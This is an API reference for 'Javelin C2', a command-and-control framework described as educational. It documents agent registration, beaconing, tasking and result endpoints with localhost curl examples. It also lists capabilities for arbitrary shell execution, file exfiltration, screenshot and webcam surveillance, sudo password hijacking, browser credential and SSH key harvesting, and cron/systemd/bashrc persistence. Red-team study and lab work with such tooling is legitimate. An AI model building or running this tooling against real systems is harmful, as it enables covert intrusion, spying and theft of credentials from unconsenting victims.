# 🔗 API Reference

> **REST API Documentation for Javelin C2 Framework**  
> Complete endpoint reference and JSON schemas for educational security research

## 📡 Communication Overview

The Javelin C2 framework uses a RESTful API for agent communication and web interface control. All communication is JSON-based with Bearer token authentication.

### **Base URL Structure**
```
http://your-server:7878/api/
```

### **Authentication**
All API endpoints require Bearer token authentication:
```http
Authorization: Bearer <auth-token>
```

**Default Token**: `demo-token` (educational mode)  
**Production**: Set via `JAVELIN_AUTH_TOKEN` environment variable

---

## 🤖 Agent Communication Endpoints

### **POST /api/bots/register**
**Purpose**: Initial agent registration with C2 server  
**Headers**: `Authorization: Bearer <token>`, `Content-Type: application/json`

#### Request Schema
```json
{
  "id": "string",          // Unique agent identifier (hostname-user-java)
  "os": "string",          // Operating system info
  "java": "string",        // Java version
  "user": "string"         // Username agent is running as
}
```

#### Response Schema
```json
{
  "status": "registered"
}
```

#### Example Request
```bash
curl -X POST http://localhost:7878/api/bots/register \
  -H "Authorization: Bearer demo-token" \
  -H "Content-Type: application/json" \
  -d '{
    "id": "jaopd-laptop-java21",
    "os": "Linux 6.17.0-23-generic",
    "java": "21.0.1",
    "user": "jaopd"
  }'
```

### **GET /api/beacon**
**Purpose**: Agent heartbeat and task polling  
**Headers**: `Authorization: Bearer <token>`, `X-Bot-ID: <agent-id>`

#### Response Schema
```json
{
  "status": "ok",
  "tasks": [
    {
      "id": "string",           // Unique task ID
      "botId": "string",        // Target agent ID
      "type": "string",         // Task type (see Task Types below)
      "params": {               // Task-specific parameters
        "command": "string",    // For shell tasks
        "path": "string",       // For file tasks
        "action": "string"      // Task-specific action
      },
      "createdAt": "2026-05-03T22:34:15.123Z"
    }
  ]
}
```

#### Example Beacon Call
```bash
curl -X GET http://localhost:7878/api/beacon \
  -H "Authorization: Bearer demo-token" \
  -H "X-Bot-ID: jaopd-laptop-java21"
```

### **POST /api/results**
**Purpose**: Submit task execution results  
**Headers**: `Authorization: Bearer <token>`, `Content-Type: application/json`

#### Request Schema
```json
{
  "taskId": "string",       // Task ID from beacon response
  "status": "string",       // "success" or "error"
  "output": "string"        // Task output or error message
}
```

#### Response Schema
```json
{
  "status": "received"
}
```

#### Example Result Submission
```bash
curl -X POST http://localhost:7878/api/results \
  -H "Authorization: Bearer demo-token" \
  -H "Content-Type: application/json" \
  -d '{
    "taskId": "uuid-1234-5678",
    "status": "success",
    "output": "jaopd\n"
  }'
```

---

## 💻 Task Creation API

### **POST /api/tasks**
**Purpose**: Create new task for specific agent (used by web interface)  
**Headers**: `Authorization: Bearer <token>`, `Content-Type: application/json`

#### Request Schema
```json
{
  "botId": "string",        // Target agent ID
  "type": "string",         // Task type (see Task Types)
  "params": {               // Task-specific parameters (varies by type)
    "command": "string",    // For shell tasks
    "path": "string",       // For file tasks
    "action": "string",     // Action to perform
    "password": "string"    // For sudo tasks
  }
}
```

#### Response Schema
```json
{
  "taskId": "string",       // Generated task ID
  "status": "created"
}
```

---

## 📋 Admin/Web Interface Endpoints

### **GET /api/admin/bots**
**Purpose**: List all registered agents  
**Headers**: `Authorization: Bearer <token>`

#### Response Schema
```json
[
  {
    "id": "string",                           // Agent identifier
    "os": "string",                           // Operating system
    "javaVersion": "string",                  // Java version
    "userName": "string",                     // Username
    "status": "online|recent|offline",        // Connection status
    "lastSeen": "2026-05-03T22:34:15.123Z",  // Last beacon time
    "createdAt": "2026-05-03T20:10:05.456Z"  // Registration time
  }
]
```

### **GET /api/admin/tasks**
**Purpose**: List recent tasks (for monitoring)  
**Headers**: `Authorization: Bearer <token>`  
**Query Parameters**: `limit` (default: 50, max: 200)

#### Response Schema
```json
[
  {
    "id": "string",                           // Task ID
    "botId": "string",                        // Target agent
    "type": "string",                         // Task type
    "status": "pending|success|error",        // Execution status
    "output": "string",                       // Result output
    "createdAt": "2026-05-03T22:34:15.123Z",  // Creation time
    "completedAt": "2026-05-03T22:34:16.789Z" // Completion time (if completed)
  }
]
```

---

## 🎯 Task Types & Parameters

### **Core System Tasks**

#### **`sysinfo`** - System Information
Gathers comprehensive system information for reconnaissance.

**Parameters**: `{}` (no parameters required)

**Output Example**:
```
=== SYSTEM INFORMATION ===
Hostname: jaopd-laptop
OS: Linux 6.17.0-23-generic
Java: 21.0.1
Username: jaopd
Working Directory: /home/jaopd
Network Interfaces: [eth0: 192.168.1.100, lo: 127.0.0.1]
```

#### **`shell`** - Single Command Execution
Execute arbitrary shell commands on target system.

**Parameters**:
```json
{
  "command": "whoami"        // Command to execute
}
```

**Output**: Raw command output with exit code

#### **`shell_session`** - Interactive Shell Session
Manage persistent shell sessions for complex operations.

**Parameters**:
```json
{
  "action": "start|stop|status|command",  // Session action
  "command": "cd /tmp && ls -la"          // For action=command
}
```

**Output**: Session status or command results

#### **`process`** - Process Management
List, monitor, and manage running processes.

**Parameters**:
```json
{
  "action": "list|kill",     // Process action
  "pid": "1234"             // For action=kill
}
```

### **File System Tasks**

#### **`file`** - File Operations
Comprehensive file system operations for data exfiltration.

**Parameters**:
```json
{
  "action": "read|write|list|delete",  // File operation
  "path": "/path/to/file",            // Target path
  "content": "file content"           // For action=write
}
```

**Output**: File contents, directory listings, or operation status

### **Surveillance Tasks**

#### **`screenshot`** - Desktop Capture
Capture desktop screenshots for visual surveillance.

**Parameters**: `{}` (no parameters required)

**Output**: Base64-encoded PNG image data
```
data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAA...
```

#### **`webcam`** - Camera Capture
Capture photos from system cameras.

**Parameters**:
```json
{
  "device": "0"             // Camera device index (optional)
}
```

**Output**: Base64-encoded JPEG image data

### **Credential Harvesting**

#### **`sudo`** - Privilege Escalation
Perform sudo hijacking and password capture techniques.

**Parameters**:
```json
{
  "action": "set_password|install_hijack|dump_passwords",
  "password": "user_password"        // For action=set_password
}
```

**Output**: Hijack installation status or captured credentials

#### **`browser`** - Browser Data Extraction
Extract passwords, cookies, and browsing data from browsers.

**Parameters**:
```json
{
  "browser": "chrome|firefox|all",   // Target browser
  "data_type": "passwords|cookies|history"
}
```

**Output**: Extracted browser data in structured format

#### **`credential`** - SSH/Config Harvesting
Collect SSH keys, configuration files, and system credentials.

**Parameters**:
```json
{
  "target": "ssh_keys|config_files|all"  // Credential target
}
```

**Output**: Found credential files and their contents

### **Persistence Tasks**

#### **`persistence`** - Backdoor Installation
Install persistence mechanisms for maintaining access.

**Parameters**:
```json
{
  "method": "cron|systemd|bashrc",   // Persistence method
  "payload": "java -jar agent.jar"   // Command to persist
}
```

**Output**: Persistence installation status and verification

---

## ⚡ Real-Time Communication

### **Agent Beacon Pattern**
1. **Registration**: Agent sends initial registration
2. **Polling Loop**: Agent polls `/api/beacon` every 5-7 seconds (with jitter)
3. **Task Execution**: Execute received tasks and submit results
4. **Status Updates**: Update last-seen timestamp on each beacon

### **Timeout Handling**
- **Task Timeout**: 30 seconds default for command execution
- **Connection Timeout**: Agent marked offline after 5 minutes
- **Retry Logic**: 3 retry attempts for failed HTTP requests

### **Error Handling**
All endpoints return appropriate HTTP status codes:
- `200` - Success
- `400` - Bad Request (malformed JSON, missing fields)
- `401` - Unauthorized (invalid/missing token)
- `500` - Internal Server Error

---

## 🔒 Security Considerations

### **Educational Safeguards**
- **Required Environment Variable**: `JAVELIN_LAB_ACK=1` must be set
- **Token-Based Authentication**: Prevents unauthorized access
- **Local Deployment Focus**: Designed for controlled lab environments

### **Production Security**
- **HTTPS Recommended**: Use reverse proxy (nginx/Apache) for TLS
- **Strong Token**: Generate cryptographically secure auth tokens
- **Network Isolation**: Deploy in isolated network segments
- **Access Controls**: Implement IP-based access restrictions

### **Data Handling**
- **Base64 Encoding**: Binary data (images) transmitted as Base64
- **UTF-8 Text**: All text data uses UTF-8 encoding
- **JSON Escaping**: Proper escaping for special characters in output

---

## 📝 Example Communication Flow

```mermaid
sequenceDiagram
    participant A as Agent
    participant C as C2 Server
    participant W as Web Interface

    A->>C: POST /api/bots/register
    C->>A: {"status": "registered"}
    
    loop Every 5-7 seconds
        A->>C: GET /api/beacon
        C->>A: {"status": "ok", "tasks": [...]}
        
        alt If tasks received
            A->>A: Execute task
            A->>C: POST /api/results
            C->>A: {"status": "received"}
        end
    end
    
    W->>C: POST /api/tasks (create new task)
    C->>W: {"taskId": "...", "status": "created"}
    
    Note over A,C: Task picked up on next beacon
```

---

## 🧪 Testing the API

### **Development Environment**
```bash
# Start server with educational mode
export JAVELIN_LAB_ACK=1
java -jar server/build/libs/javelin-server.jar

# Test agent registration
curl -X POST http://localhost:7878/api/bots/register \
  -H "Authorization: Bearer demo-token" \
  -H "Content-Type: application/json" \
  -d '{"id":"test-bot","os":"Linux","java":"21","user":"test"}'

# Create a test task
curl -X POST http://localhost:7878/api/tasks \
  -H "Authorization: Bearer demo-token" \
  -H "Content-Type: application/json" \
  -d '{"botId":"test-bot","type":"sysinfo","params":{}}'

# Check for tasks (simulate agent)
curl -X GET http://localhost:7878/api/beacon \
  -H "Authorization: Bearer demo-token" \
  -H "X-Bot-ID: test-bot"
```

### **Response Time Expectations**
- **Beacon Calls**: < 100ms (local), < 500ms (network)
- **Task Creation**: < 50ms
- **File Operations**: Varies by file size
- **Screenshot Capture**: 1-3 seconds depending on display resolution

---

*For additional examples and integration guides, see the [Development Guide](DEVELOPMENT.md) and [Architecture Guide](ARCHITECTURE.md).*